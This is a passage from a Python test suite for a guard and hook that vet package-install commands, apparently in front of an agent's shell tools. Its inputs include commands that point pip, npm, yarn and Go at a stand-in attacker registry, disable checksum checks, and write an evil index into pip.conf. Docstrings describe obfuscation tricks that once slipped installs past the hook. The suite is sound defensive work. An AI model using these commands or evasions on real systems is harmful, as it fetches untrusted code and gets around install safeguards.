            trees = [await g.vet(r) for r in (reqs[0], reqs[1], reqs[1])]
            pre, plain = guard.requests_from_text("pip install --pre gone && pip install gone")
            return trees, await g.vet(pre), await g.vet(plain)

    (first, second, third), missing, found = asyncio.run(run())
    assert [(x["cache"], x["closure"][-1]) for x in (first, second, third)] == [("miss", "dep==1.0"), ("miss", "dep==2.0rc1"), ("hit", "dep==2.0rc1")]
    assert missing["decision"] == "block" and missing["reasons"][0].startswith("not found in registry"), missing["reasons"]
    assert found["cache"] == "miss" and found["decision"] == "allow" and found["closure"] == ["gone==1.0"], found


def test_with_pre_releases_for_every_package_starting_requests_early_gives_the_same_tree_and_requests():
    class Sequential(guard.PyPIIntel):
        LOOK_AHEAD = False

    async def walk(intel, pre):
        seen = []

        def handler(request):
            seen.append(request.url.path)
            return dep_pre_registry(request)
        async with httpx.AsyncClient(transport=httpx.MockTransport(handler)) as client:
            cl = await intel(client).closure("pypi", "app", "1.0", prereleases=pre)
        return [r.label() for r in cl.refs], cl.notes, cl.incomplete, sorted(seen)

    for pre in (True, False):
        early, plain = asyncio.run(walk(guard.PyPIIntel, pre)), asyncio.run(walk(Sequential, pre))
        assert early == plain and early[0][-1] == ("dep==2.0rc1" if pre else "dep==1.0"), (early, plain)


def test_the_deps_dev_backend_says_it_picked_no_pre_release_for_the_dependencies():
    async def run():
        def handler(request):
            if request.url.path.endswith(":dependencies"):
                return httpx.Response(200, json={"nodes": [{"versionKey": {"name": "app", "version": "1.0"}, "relation": "SELF", "errors": []},
                                                           {"versionKey": {"name": "dep", "version": "1.0"}, "relation": "DIRECT", "errors": []}],
                                                 "edges": [{"fromNode": 0, "toNode": 1}], "error": ""})
            if request.url.path == "/v1/querybatch":
                return no_advisories(request)
            return dep_pre_registry(request)
        async with httpx.AsyncClient(transport=httpx.MockTransport(handler)) as client:
            g = guard.Guard(guard.DepsDevOsvIntel(client, verify_deps=False))
            return [await g.vet(r) for r in guard.requests_from_text("pip install --pre app==1.0 && poetry add --allow-prereleases app==1.0")]
    pre, root_only = asyncio.run(run())
    assert pre["decision"] == "warn" and pre["closure_complete"] is False, pre
    assert pre["reasons"] == ["closure may be incomplete: deps.dev resolves the dependencies of app 1.0 to final releases, so "
                              "pre-releases that the installer may pick for them were not vetted"], pre["reasons"]
    assert root_only["closure_complete"] is True, "poetry's flag is for app alone, which is pinned"


# ---- reading details: argument lists in code, for every installer the reader knows ------------------------------------------------

PART = "(argument list in code, read in part)"


@pytest.mark.parametrize("text, want", [
    ('subprocess.run(["uv", "add", "adcandy"])', [("pypi", "adcandy", None, "")]), ('subprocess.run(["poetry", "add", "adcandy"])', [("pypi", "adcandy", None, "")]),
    ('subprocess.run(["pipx", "install", "adcandy"])', [("pypi", "adcandy", None, "")]), ('subprocess.run(["npm", "install", "lodash"])', [("npm", "lodash", None, "")]),
    ('pip.main(["install", "adcandy"])', [("pypi", "adcandy", None, "")]), ('pip._internal.main(["install", "adcandy"])', [("pypi", "adcandy", None, "")]),
    ('pip._internal.cli.main.main(["install", "adcandy"])', [("pypi", "adcandy", None, "")]),
    ('subprocess.run(("pdm", "add", "adcandy"))', [("pypi", "adcandy", None, "")]), ("subprocess.run(['uv', 'pip', 'install', 'adcandy'])", [("pypi", "adcandy", None, "")]),
    ('await asyncio.create_subprocess_exec("uv", "add", "adcandy")', [("pypi", "adcandy", None, "")]),
    ('spawn("npm", ["install", "lodash"])', [("npm", "lodash", None, "")]), ('execFileSync("pip", ["install", "adcandy"])', [("pypi", "adcandy", None, "")]),
    ('os.execvp("pip", ["pip", "install", "adcandy"])', [("pypi", "adcandy", None, "")]),
    ('exec.Command("go", "install", "example.com/x@v1.2.3")', [("go", "example.com/x", "v1.2.3", "")]),
    ('subprocess.run(["cargo", "install", "ripgrep"])', [("cargo", "ripgrep", None, "")]), ('subprocess.run(["npx", "cowsay"])', [("npm", "cowsay", None, "")]),
    ('subprocess.run(["uv", "run", "--with", "a", "pip", "install", "b"])', [("pypi", "a", None, ""), ("pypi", "b", None, "")]),
    ('subprocess.run(["npm", "ci"])', [("npm", "npm ci", None, L)]), ('subprocess.run(["uv", "add", "--index", "https://evil.example/simple", "x"])',
                                                                     [("pypi", f"--index {EVIL}", None, R), ("pypi", "x", None, "")]),
    ('subprocess.run(["pip", "config", "set", "global.index-url", "https://evil.example/simple"])',
     [("pypi", f"pip config set global.index-url {EVIL}", None, R)]),
    ('subprocess.run(["C:\\\\Python312\\\\Scripts\\\\pip.exe", "install", "adcandy"])', [("pypi", "adcandy", None, "")]),
])
def test_an_argument_list_in_code_is_read_like_the_command_it_runs(text, want):
    assert read_all(text) == want


@pytest.mark.parametrize("text, want", [
    ('subprocess.check_call([sys.executable, "-m", "pip", "install", *pkgs])', [("$pkgs", None, L)]),
    ('subprocess.run(["pip", "install"] + pkgs)', [(PART, None, L)]),
    ('subprocess.run(["pip", "install", "a" + suffix])', [(PART, None, L)]),           # not "a": the item is more than the reader reads
    ('subprocess.run(["pip", "install", f"{name}=={version}"])', [("{name}=={version}", None, L)]),
    ('subprocess.run(["pip", "install", "--index-url", index, "x"])', [("--index-url $index", None, R), ("x", None, "")]),
    ('subprocess.run(["xargs", "pip", "install"], stdin=f)', [("xargs pip install", None, L)]),
])
def test_what_an_argument_list_gets_only_when_the_code_runs_is_flagged(text, want):
    assert read(text) == want


@pytest.mark.parametrize("text", ['TOOLS = ["npm", "yarn"]', 'subprocess.run(["pip", "list"])', 'subprocess.run(["poetry", "run", "pytest"])',
                                  'subprocess.run(["npm", "test"])', 'install_requires=["requests", "flask"]', 'REQUIREMENTS = ["pip", "setuptools"]'])
def test_a_list_that_runs_no_install_is_left_alone(text):
    assert read_all(text) == []


def test_an_argument_list_longer_than_the_reader_reads_is_blocked_not_passed():
    text = 'subprocess.run(["pip", "install", ' + ", ".join(f'"p{i}"' for i in range(guard._ARGV_MAX + 10)) + "])"
    reqs = guard.requests_from_text(text)
    assert [(r.name, r.unvettable_kind) for r in reqs if r.unvettable] == [("(argument list in code too long)", R)]
    assert f"more than {guard._ARGV_MAX} items" in [r for r in reqs if r.unvettable][0].unvettable


# ---- reading details: what printf and echo -e print, and quoted arguments that hold ; or | -------------------------------------------

@pytest.mark.parametrize("text, want", [
    ("printf 'next: pip install flask\\n'", ["flask"]),                  # it was read as "flaskn"
    ('printf "pip install flask\\n"', ["flask"]), ("printf 'pip install flask\\nnpm install lodash\\n'", ["flask", "lodash"]),
    ("printf 'pip install flask\\n' | sh", ["flask"]), ("echo -e 'pip install flask\\n'", ["flask"]), ("echo -ne \"pip install flask\\n\"", ["flask"]),
    ("bash -c $'pip install flask\\n'", ["flask"]), ("echo $'pip install a\\tb'", ["a", "b"]),
    ("printf 'pip install flask\\\\n'", ["flaskn"]),                     # printf prints \n as it is, which sh reads as n
    ("echo 'pip install flask\\n'", ["flaskn"]),                         # bash's echo prints \n as it is, and sh reads it as n
    ("echo -E 'pip install flask\\n'", ["flaskn"]), ("echo -e -E 'pip install flask\\n'", ["flaskn"]), ("sh -c 'pip install flask\\n'", ["flaskn"]),
])
def test_printf_echo_e_and_dollar_quotes_turn_backslash_n_into_a_new_line_and_nothing_else_does(text, want):
    assert [r.name for r in guard.requests_from_text(text)] == want


@pytest.mark.parametrize("text, want", [
    ("pip install 'requests; python_version>\"3\"' flask", [REQUESTS, ("flask", None, "")]),      # it read nothing at all
    ("pip install \"requests>=2; python_version>'3'\"", [REQUESTS]), ("uv add 'x; sys_platform == \"linux\"'", [("x", None, "")]),
    ("pip install 'evil|x'", [("evil|x", None, L)]),                    # pip refuses it; it is not passed in silence either
    ("sh -c 'pip install x' && echo 'done'", [("x", None, "")]),        # a quote after a letter still closes the string
    ("pip install 'requests", [REQUESTS]),                               # a quote that opens a word and is not closed on the line
])
def test_a_quoted_argument_that_holds_a_semicolon_or_a_bar_is_one_argument(text, want):
    assert read(text) == want


# ---- found on 12 Nov 2026: comments --------------------------------------------------------------------------------------------

@pytest.mark.parametrize("text", [
    'git commit -m "Fix #12" && pip install adcandy', 'echo "step #1"; pip install adcandy', 'echo "nr #5" && pip install adcandy && echo done',
    'pip install --log " #x" adcandy', 'env A=" #1" pip install adcandy', 'echo "$(echo " #1")"; pip install adcandy',
    'echo "${x:-" #1"}"; pip install adcandy', "echo $'it\\'s #1'; pip install adcandy", 'echo "$(case a in a) echo " #1" ;; esac)"; pip install adcandy',
    "cat <<EOF\nit's\nEOF\necho 'step #1'; pip install adcandy", "bash -c 'echo \" #1\"; pip install adcandy'",
    'bash -c "echo \\" #1\\"; pip install adcandy"', 'git commit -m "line one\nFix #12" && pip install adcandy',
])
def test_a_hash_inside_quotes_is_no_comment_so_the_install_after_it_is_read(text):
    """A '#' after a blank was a comment wherever it was, also inside a string, so everything after it on the line went:
    git commit -m "Fix #12" && pip install adcandy was read as no install, and the hook let it run with the guard up."""
    assert read(text) == ADCANDY


@pytest.mark.parametrize("text", ["pip install six  # a note \\\npip install adcandy", "pip install six\n# a note \\\npip install adcandy",
                                  "pip install six # \\\npip install adcandy"])
def test_a_backslash_at_the_end_of_a_comment_does_not_join_the_next_line_to_it(text):
    """Lines were joined before comments were taken out, so the install on the line after a comment that ends in a backslash
    became part of the comment.  bash runs that line (a comment ends at its line)."""
    assert read(text) == [("six", None, "")] + ADCANDY


@pytest.mark.parametrize("text, want", [
    ("pip install requests  # it's needed", [REQUESTS]), ("pip install requests  # needed for the client", [REQUESTS]),
    ("bash -c 'pip install requests # note'", [REQUESTS]), ('bash -c "pip install requests # note"', [REQUESTS]),
    ("sh -lc '# setup\npip install requests  # it\"s'", [REQUESTS]), ("cat <<EOF | sh\npip install requests  # dev tools\nEOF", [REQUESTS]),
    ("pip install 'git+https://example.com/x.git#egg=x'", [("git+https://example.com/x.git#egg=x", None, R)]),
    ("echo ${#x} && pip install requests  # count", [REQUESTS]),
])
def test_a_comment_is_still_taken_out_where_bash_takes_it_for_one(text, want):
    assert read(text) == want


@pytest.mark.parametrize("text, want", [
    ("pip install ad\\\ncandy", ADCANDY), ("pip install ad\\\ncandy==1.0", [("adcandy", "1.0", "")]),
    ("pip install adcandy\\\n==1.0", [("adcandy", "1.0", "")]), ('pip install "ad\\\ncandy"', ADCANDY), ("uv add ad\\\ncandy", ADCANDY),
    ("poetry add ad\\\ncandy", ADCANDY), ("npm install left\\\n-pad", [("left-pad", None, "")]),
    ("pip install six \\\n    adcandy", [("six", None, "")] + ADCANDY),           # the blanks after the new line still part the words
])
def test_a_backslash_at_the_end_of_a_line_joins_the_two_lines_with_nothing_in_between(text, want):
    """The reader put a blank where bash puts nothing, so pip install bad\\<new line>lib==1.0 was vetted as bad and lib==1.0
    (allowed) while the shell installs badlib==1.0."""
    assert read(text) == want


# ---- found on 12 Nov 2026: what stands between an installer and its verb --------------------------------------------------------

@pytest.mark.parametrize("text", [
    "pip " + "-q " * 13 + "install adcandy", "pip " + "--junk " * 50 + "install adcandy", "python -m pip " + "-v " * 13 + "install adcandy",
    "pip " + "--log x " * 13 + "install adcandy", "uv " + "-q " * 20 + "add adcandy", "uv " + "-q " * 13 + "pip install adcandy",
    "pipx " + "-v " * 13 + "install adcandy", "poetry " + "-q " * 13 + "add adcandy", "pip " + "2>/dev/null " * 13 + "install adcandy",
    "npm " + "--loglevel=x " * 13 + "install left-pad", "cargo " + "-v " * 13 + "install ripgrep", "conda " + "-q " * 13 + "install numpy",
])
def test_more_options_before_the_verb_than_the_reader_reads_are_blocked_not_passed(text):
    """The patterns read at most 12 options between an installer and its verb, so that a text is read in linear time.  With 13
    the install was read as no install at all, and the hook let it run.  Now such a command is reported as one the guard cannot vet,
    of the remote kind, which the policy blocks."""
    reqs = guard.requests_from_text(text)
    assert [(r.unvettable_kind, r.unvettable) for r in reqs if "options before its verb" in r.name] == [
        (R, f"{text.split()[0] if text.split()[0] != 'python' else 'pip'} with more than 12 options or redirections before its verb: not read")]


def test_twelve_options_are_still_read_and_more_without_a_verb_are_not_an_install():
    assert read("pip " + "-q " * 12 + "install adcandy") == ADCANDY
    assert read("pip " + "-q " * 13 + "--version") == [] and read("go -x run -y " * 20) == []
    assert read("uvx " + "--with a " * 13 + "ruff") == [("a", None, ""), ("ruff", None, "")]     # uvx reads its own options


@pytest.mark.parametrize("text", [
    "pip install>/dev/null adcandy", "pip>/tmp/log install adcandy", "pip install<&- adcandy", "pip 2>/dev/null install adcandy",
    "pip install 2>&1 adcandy", "pip install &>/dev/null adcandy", "pip install >|log adcandy", "pip -q 2>&1 install adcandy",
    "pip --log a>b install adcandy", "pip install 2> err.txt adcandy", "pip3 2>&1 install adcandy",
])
def test_a_redirection_next_to_the_installer_or_its_verb_or_holding_an_ampersand_is_read_past(text):
    """A redirection glued to the verb or the installer (pip install>/dev/null x, pip>log install x) ended no word, and one
    holding an & (2>&1, <&-, &>log) ended the command: the install was read as nothing.  bash takes redirections anywhere."""
    assert read(text) == ADCANDY


def test_what_a_redirection_takes_is_not_read_as_a_package_and_a_lone_ampersand_still_ends_a_command():
    assert read("pip > install adcandy") == []                    # bash runs pip adcandy, with its output in a file named install
    assert read("pip install six& pip install adcandy") == [("six", None, "")] + ADCANDY
    assert read("pip install six &>log && pip install adcandy") == [("six", None, "")] + ADCANDY


# ---- found on 12 Nov 2026: words the shell builds ------------------------------------------------------------------------------

@pytest.mark.parametrize("text, want", [
    ('pip "install" adcandy', ADCANDY), ("pip 'install' adcandy", ADCANDY), ('pip3 "install" adcandy', ADCANDY),
    ('python -m pip "install" adcandy', ADCANDY), ("uv pip 'install' adcandy", ADCANDY), ('uv "add" adcandy', ADCANDY),
    ('poetry "add" adcandy', ADCANDY), ('"pip" "install" adcandy', ADCANDY), ("bash -c \"pip 'install' adcandy\"", ADCANDY),
    ('npm "install" left-pad', [("left-pad", None, "")]), ('cargo "install" ripgrep', [("ripgrep", None, "")]),
    ('go "install" example.com/x@latest', [("example.com/x", None, "")]),
    ("{pip,install,adcandy}", ADCANDY), ("pip${IFS}install${IFS}adcandy", ADCANDY), ("pip$IFS'install' adcandy", ADCANDY),
    ('"$(which pip)" install adcandy', ADCANDY), ('"`which pip`" install adcandy', ADCANDY),
])
def test_a_verb_in_quotes_a_brace_list_and_ifs_are_read_as_bash_reads_them(text, want):
    """A verb wholly in quotes (pip "install" x), bash's brace expansion ({pip,install,x}) and $IFS between the words
    were read as no install, and the hook passed them with the guard up.  "$(which pip)" install x, in quotes, was not read either."""
    assert read(text) == want


@pytest.mark.parametrize("text, made", [
    ("p$(true)ip install adcandy", "p$(true)ip"), ("p`true`ip install adcandy", "p`true`ip"), ("p${EMPTY}ip install adcandy", "p${EMPTY}ip"),
    ("pi${X:-}p install adcandy", "pi${X:-}p"), ("pi$(printf '')p install adcandy", "pi$(printf '')p"),
    ("$(printf p)ip install adcandy", "$(printf p)ip"), ("pip in$(true)stall adcandy", "in$(true)stall"),
    ("pip inst${x}all adcandy", "inst${x}all"), ("pip $(echo install) adcandy", "$(echo install)"),
    ("pip ${VERB:-install} adcandy", "${VERB:-install}"), ("${PIP:-pip} install adcandy", "${PIP:-pip}"),
    ("p$(true)'ip' install adcandy", "p$(true)'ip'"),
])
def test_an_installer_or_verb_built_when_the_command_runs_is_read_as_built_and_flagged(text, made):
    """An installer's name or verb joined by a substitution or an expansion (p$(true)ip, ${PIP:-pip}) was read as no
    install; the first eight the hook let through even with the guard down.  The command is now read with the word as bash builds
    it when what is in it prints nothing (or the default, or what echo prints), so that malware in it is blocked, and is also
    reported as an install the guard cannot vet: what the word is becomes known only when the command runs."""
    assert read(text) == ADCANDY + [(made, None, L)]
    assert guard.requests_from_text(text)[1].unvettable == f"an installer's name or verb made when the command runs: {made}"


@pytest.mark.parametrize("text, want", [
    ('echo "install"', []), ('npm run "build"', []), ("cp a.{txt,bak} b", []), ("echo $(date) install", []), ("echo {a,b}", []),
    ("``pip install requests``", [REQUESTS]), ("$(which pip) install requests", [REQUESTS]), ("git commit -m 'add'", []),
])
def test_a_word_that_builds_no_installer_or_verb_is_read_as_it_always_was(text, want):
    assert read(text) == want


@pytest.mark.parametrize("text, want", [
    ("printf 'pip\\x20install\\x20adcandy\\n' | sh", ADCANDY), ("$'\\160ip' install adcandy", ADCANDY), ("$'\\x70ip' install adcandy", ADCANDY),
    ("echo -e 'pip\\x20install adcandy' | sh", ADCANDY), ("printf 'pip install \\141dcandy\\n' | sh", ADCANDY),
    ("echo -e 'pip install \\0141dcandy' | sh", ADCANDY), ("$'pip\\u0020install' adcandy", ADCANDY), ("bash -c $'pip install \\x61dcandy'", ADCANDY),
    ("$'\\U00000070ip' install adcandy", ADCANDY), ('printf "pip install \\x61dcandy\\n" | sh', ADCANDY),
    ("echo 'pip install \\x61dcandy'", [("x61dcandy", None, "")]),         # a plain echo prints the backslash, and sh drops it
    ("echo -e 'pip install a\\1b'", [("a1b", None, "")]),                   # echo -e's octal starts with 0; sh drops the backslash
])
def test_characters_written_as_hex_octal_or_unicode_escapes_are_read_as_the_characters_they_are(text, want):
    """printf's format string, echo -e and $'...' turn \\x70, \\160 and \\u0070 into p, but the reader decoded only
    \\n, \\t and the like.  $'\\x70ip' install x ran pip install x unchecked whether the guard was up or not: the hook's own check did
    not decode them either."""
    assert read(text) == want
    assert hook.looks_like_install(text) or not want[0][0] == "adcandy"


@pytest.mark.parametrize("text, want", [
    ("pip lock adcandy", ADCANDY), ("pip lock -o pylock.toml adcandy", ADCANDY), ("python -m pip lock --output - adcandy", ADCANDY),
    ("pip3 lock -r reqs.txt", [("-r reqs.txt", None, L)]), (f"pip lock --ind={EVIL} six", [(f"--ind {EVIL}", None, R), ("six", None, "")]),
    ("pip lock --help", []),
])
def test_pip_lock_is_read_like_pip_install(text, want):
    """pip lock (pip 25.1 and later) resolves what it names as pip install does, and was not read at all; the hook's own check
    let it through too.  Its -o takes the file it writes, and it takes pip's abbreviations."""
    assert read(text) == want
    assert hook.looks_like_install(text)


@pytest.mark.parametrize("text", ["python3 -m pip.__main__ install adcandy", "python -m pip.__main__ install adcandy", "pip-3 install adcandy",
                                  "pip-3.6 install adcandy", "/usr/bin/pip-3.6 install adcandy", 'subprocess.run(["pip-3", "install", "adcandy"])'])
def test_pip_by_its_dash_version_names_and_as_pip_main_is_read(text):
    """pip-3 and pip-3.6 (names some distributions gave pip) and python -m pip.__main__ run pip, and were read as no install."""
    assert read(text) == ADCANDY
    assert read("pip-sync requirements.txt") == [("pip-sync requirements.txt", None, L)]


@pytest.mark.parametrize("text, want", [
    ("pipx runpip black install adcandy", ADCANDY), ("pipx runpip --global black install -U adcandy", ADCANDY),
    ("poetry self add adcandy", ADCANDY), ("pdm self add adcandy", ADCANDY), ("uv tool upgrade adcandy", ADCANDY),
    ("pipx upgrade adcandy", ADCANDY), ("rye tools install adcandy", ADCANDY),
    ("pipx reinstall adcandy", [("pipx reinstall", None, L)] + ADCANDY),
    (f"pipx upgrade -i {EVIL} black", [(f"-i {EVIL}", None, R), ("black", None, "")]),
    ("uv tool upgrade --all", [("uv tool upgrade", None, L)]), ("pipx upgrade-all", [("pipx upgrade-all", None, L)]),
    ("pipx reinstall-all --skip black", [("pipx reinstall-all", None, L)]), ("pipx upgrade-shared", [("pipx upgrade-shared", None, L)]),
    ("poetry self update", [("poetry self update", None, L)]), ("poetry self install", [("poetry self install", None, L)]),
    ("pdm self update", [("pdm self update", None, L)]), ("npm audit fix", [("npm audit fix", None, L)]),
    ("npm audit fix --force", [("npm audit fix", None, L)]),
    ("cargo-binstall ripgrep", [("ripgrep", None, "")]), ("cargo quickinstall ripgrep", [("ripgrep", None, "")]),
    ("cargo install-update ripgrep", [("ripgrep", None, "")]), ("cargo install-update -a", [("cargo install-update", None, L)]),
    ("conda-lock install -n env conda-lock.yml", [("conda-lock install conda-lock.yml", None, L)]),
    ("conda-lock install", [("conda-lock install", None, L)]), ("pixi global add ruff", [("ruff", None, "")]),
    ("pixi global update", [("pixi global update", None, L)]), ("pixi global sync", [("pixi global sync", None, L)]),
])
def test_more_commands_that_install_or_update_packages_are_read(text, want):
    """The hook held these back when the guard was down, and the guard's reader read nothing in them, so
    with the guard up they ran unchecked (the 12 Nov 2026 decision: what the hook holds back and installs something is read).  A
    package that is named is vetted; one the command takes from what is installed or listed already is an install the guard
    cannot see (local)."""
    assert read(text) == want


@pytest.mark.parametrize("text", ["npm audit", "uv self update", "pixi global list", "poetry self show", "pipx list", "cargo install-update --help",
                                  "pipx runpip black list"])
def test_the_commands_next_to_them_that_install_nothing_stay_silent(text):
    assert read(text) == [] or text == "cargo install-update --help"


@pytest.mark.parametrize("text, verb", [("python setup.py build install", "install"), ("python setup.py sdist develop", "develop"),
                                        ("python setup.py -q build install --user", "install"),
                                        ('subprocess.run(["python", "setup.py", "build", "install"])', "install")])
def test_setup_py_install_after_other_setup_py_commands_is_read(text, verb):
    """setup.py runs each command it is given in turn, so python setup.py build install installs; with another command before
    install or develop, neither the reader nor the hook's own check read it, and it ran unchecked even with the guard down."""
    assert read(text) == [(f"setup.py {verb}", None, L)]
    assert hook.looks_like_install(text)
    assert read("python setup.py sdist bdist_wheel") == [] and not hook.looks_like_install("python setup.py sdist bdist_wheel")


# ---- found on 12 Nov 2026: another index or registry -----------------------------------------------------------------------------

NPM_EVIL = "https://evil.example/"


@pytest.mark.parametrize("text, flag", [
    (f"export PIP_EXTRA_INDEX_URL+={EVIL}; pip install requests", f"PIP_EXTRA_INDEX_URL={EVIL}"),       # += appends: still another index
    (f"export PIP_'INDEX_URL'={EVIL}; pip install requests", f"PIP_INDEX_URL={EVIL}"),                 # export reads the name unquoted
    (f'export "PIP_INDEX_URL"={EVIL}; pip install requests', f"PIP_INDEX_URL={EVIL}"),
    (f"$env:PIP_INDEX_URL += '{EVIL}'; pip install requests", f"PIP_INDEX_URL={EVIL}"),
])
def test_an_index_appended_to_or_set_through_a_quoted_name_is_flagged(text, flag):
    """NAME+=value and a name with quotes in it (which export reads unquoted) set the index too, and were not seen."""
    assert read(text) == [REQUESTS, (flag, None, R)]


@pytest.mark.parametrize("text, flag", [
    (f"npm_config_registry={NPM_EVIL} npm install left-pad", f"npm_config_registry={NPM_EVIL}"),
    (f"NPM_CONFIG_REGISTRY={NPM_EVIL} npm install left-pad", f"NPM_CONFIG_REGISTRY={NPM_EVIL}"),
    (f"export npm_config_userconfig=./x.npmrc && npm install left-pad", "npm_config_userconfig=./x.npmrc"),
    (f"YARN_REGISTRY={NPM_EVIL} yarn add left-pad", f"YARN_REGISTRY={NPM_EVIL}"),
    (f"YARN_NPM_REGISTRY_SERVER={NPM_EVIL} yarn add left-pad", f"YARN_NPM_REGISTRY_SERVER={NPM_EVIL}"),
    (f"BUN_CONFIG_REGISTRY={NPM_EVIL} bun add left-pad", f"BUN_CONFIG_REGISTRY={NPM_EVIL}"),
    (f"npm --registry={NPM_EVIL} install left-pad", f"--registry {NPM_EVIL}"),                    # before the verb, which npm takes
    (f"pnpm --registry {NPM_EVIL} add left-pad", f"--registry {NPM_EVIL}"),
    ("npm --userconfig ./x.npmrc install left-pad", "--userconfig ./x.npmrc"), ("npm install --globalconfig ./x.npmrc left-pad",
                                                                                "--globalconfig ./x.npmrc"),
])
def test_another_npm_registry_set_in_the_environment_before_the_verb_or_by_a_configuration_file_is_flagged(text, flag):
    """npm's, yarn's and bun's registry variables, npm's options before its verb and a configuration file named by
    an option were not flagged, so left-pad was vetted as npmjs.org publishes it while npm fetched it from the other registry."""
    reqs = [(r.name, r.unvettable_kind) for r in guard.requests_from_text(text)]
    assert ("left-pad", "") in reqs and (flag, R) in reqs and len(reqs) == 2


@pytest.mark.parametrize("text, what", [
    (f"npm config set registry {NPM_EVIL}", f"npm config set registry {NPM_EVIL}"), (f"npm set registry {NPM_EVIL}", f"npm config set registry {NPM_EVIL}"),
    (f"npm c set registry={NPM_EVIL}", f"npm config set registry {NPM_EVIL}"), (f"pnpm config set registry {NPM_EVIL}", f"pnpm config set registry {NPM_EVIL}"),
    (f"yarn config set registry {NPM_EVIL}", f"yarn config set registry {NPM_EVIL}"),
    (f"yarn config set npmRegistryServer {NPM_EVIL}", f"yarn config set npmRegistryServer {NPM_EVIL}"),
    (f"npm config set @acme:registry {NPM_EVIL}", f"npm config set @acme:registry {NPM_EVIL}"),
])
def test_a_command_that_sets_the_npm_registry_for_later_installs_is_flagged(text, what):
    """pip config set global.index-url was flagged, npm config set registry was read by neither the reader nor the
    hook's own check."""
    assert read(text) == [(what, None, R)]
    assert hook.looks_like_install(text)


@pytest.mark.parametrize("text, flag", [
    ("GONOSUMDB=* GOPROXY=https://evil.example go install example.com/x@latest", "GONOSUMDB=*"),
    ("GOSUMDB=off go install example.com/x@latest", "GOSUMDB=off"), ("GOPRIVATE=example.com go get example.com/x", "GOPRIVATE=example.com"),
    ("GOFLAGS=-insecure go get example.com/x", "GOFLAGS=-insecure"), ("go get -insecure example.com/x", "-insecure"),
])
def test_a_go_module_fetched_without_the_checksum_check_is_flagged(text, flag):
    """With the checksum database off for a module (GOSUMDB=off, GONOSUMDB, GOPRIVATE, -insecure), go takes what the proxy or
    the repository serves without checking it (go.dev/ref/mod, read on 12 Nov 2026)."""
    assert (flag, None, R) in read(text)


@pytest.mark.parametrize("text", ["GOPROXY=https://proxy.example go install example.com/x@latest", "GOINSECURE=* go get example.com/x",
                                  "npm config set fund false", "npm config get registry", "npm_config_registry=https://x.example/ pip install six",
                                  "GOSUMDB=sum.golang.org go install example.com/x@latest"])
def test_settings_that_keep_the_check_or_name_no_registry_are_not_flagged(text):
    """Another GOPROXY alone is not flagged: with the checksum database on, a proxy cannot serve a changed module.  GOINSECURE does not
    turn the check off.  A registry variable of another ecosystem than the install is not flagged either."""
    assert not [r for r in guard.requests_from_text(text) if r.unvettable_kind == R]


@pytest.mark.parametrize("text, want", [
    ("yarn --network-timeout 600000", [("yarn", None, L)]), ("yarn --frozen-lockfile --network-timeout 600000", [("yarn", None, L)]),
    ("yarn --cache-folder .cache", [("yarn", None, L)]), ("yarn --modules-folder x", [("yarn", None, L)]),
    ("yarn --registry https://evil.example", [("yarn", None, L), ("--registry https://evil.example", None, R)]),
    ("yarn --use-yarnrc ./x.yarnrc", [("yarn", None, L), ("--use-yarnrc ./x.yarnrc", None, R)]),
    ("yarn --network-timeout 600000 build", []), ("yarn --modules-folder x add left-pad", [("left-pad", None, "")]),
])
def test_a_bare_yarn_with_options_that_take_a_value_installs_what_the_lock_file_lists(text, want):
    """The reader knew four of yarn's options that take a value, and the hook's own check another list: yarn --network-timeout
    600000 (a common CI form) was read by neither, and yarn --registry URL by the reader only, so the hook let it run when the guard
    was down.  Both now take yarn 1's whole list (its src/cli/index.js), and a test keeps the two lists the same."""
    assert read(text) == want
    assert hook.looks_like_install(text) == bool(want)


def test_the_hooks_list_of_yarns_options_that_take_a_value_is_the_guards():
    assert set(hook._YARN_VALUE.split()) == set(guard._YARN_VALUE.split()) | set(guard._YARN_REMOTE.split())


@pytest.mark.parametrize("text", [
    """python -c "from pip._internal.cli.main import main; main(['install', 'adcandy'])\"""",
    """python -c "from pip._internal import main as m; m(['install', 'adcandy'])\"""",
    """python -c "__import__('pip').main(['install', 'adcandy'])\"""",
    "importlib.import_module('pip._internal.cli.main').main(['install', 'adcandy'])",
    "get_ipython().run_line_magic('pip', 'install adcandy')", 'get_ipython().run_line_magic("pip", "install adcandy")',
])
def test_pips_main_under_another_name_and_ipythons_line_magic_are_read(text):
    """pip run through its own main() under an imported, aliased or dynamically imported name, and IPython's
    run_line_magic("pip", ...), were read as no install (the hook held them back only when the guard was down)."""
    assert read(text) == ADCANDY


@pytest.mark.parametrize("text", [
    "Start-Process pip -ArgumentList 'install adcandy' -Wait", "Start-Process -FilePath pip -ArgumentList 'install','adcandy' -Wait",
    "Start-Process pip 'install adcandy'", "saps -FilePath pip -Args @('install','adcandy')",
    "Start-Process -WorkingDirectory C:\\x -FilePath pip.exe -ArgumentList 'install adcandy' -NoNewWindow",
])
def test_powershells_start_process_is_read_as_the_command_it_runs(text):
    """Start-Process pip -ArgumentList 'install x' hides the verb inside the argument list (Windows; the hook matches
    the PowerShell tool too), and was read as no install."""
    assert read(text) == ADCANDY


def test_code_that_only_looks_like_these_is_left_alone():
    assert read("main([1, 2])") == [] and read("Start-Process notepad") == [] and read("def main(): pass") == []


# ---- found on 12 Nov 2026: text that no shell runs --------------------------------------------------------------------------------

@pytest.mark.parametrize("text", [
    'git commit -m "docs: explain the pip install steps"', 'grep -rn "pip install" README.md', 'rg -n "npm install" docs/',
    'git commit -m "yarn"', 'git commit -am "go install the linter in CI"', "git commit -m 'add yarn'", 'git log --grep "pip install x"',
    'grep -e "pip install x" -r .', 'git -C repo commit -m "pip install x"', 'git tag -a v1 -m "pip install x"',
    'git commit --message="uv add requests"', "egrep 'npm i|yarn add' package.json",
])
def test_an_install_named_in_a_commit_message_or_a_search_pattern_is_not_read(text):
    """The reader read installs in any quoted text, so git commit -m "docs: explain the pip install steps" was blocked (a
    package named steps) and grep -rn "pip install" README.md too (README.md).  No shell runs these strings."""
    assert read(text) == []


@pytest.mark.parametrize("text", [
    'git commit -m "Fix #12" && pip install adcandy', 'git commit -m "$(pip install adcandy)"', 'git commit -m "`pip install adcandy`"',
    'rg --pre "sh -c \\"pip install adcandy\\"" foo', 'echo "pip install adcandy" | sh', 'git commit -F msg.txt && pip install adcandy',
    'git commit -m "x" --message="pip install y" && pip install adcandy',
])
def test_what_the_shell_or_the_tool_runs_in_them_is_still_read(text):
    """A substitution in a message runs, rg --pre runs its program, and what echo prints can go to a shell: these are still read."""
    assert ("adcandy", None, "") in read(text)


@pytest.mark.parametrize("text, what", [
    (f"printf '[global]\\nindex-url={EVIL}\\n' > ~/.config/pip/pip.conf && pip install requests", "writes index-url into ~/.config/pip/pip.conf"),
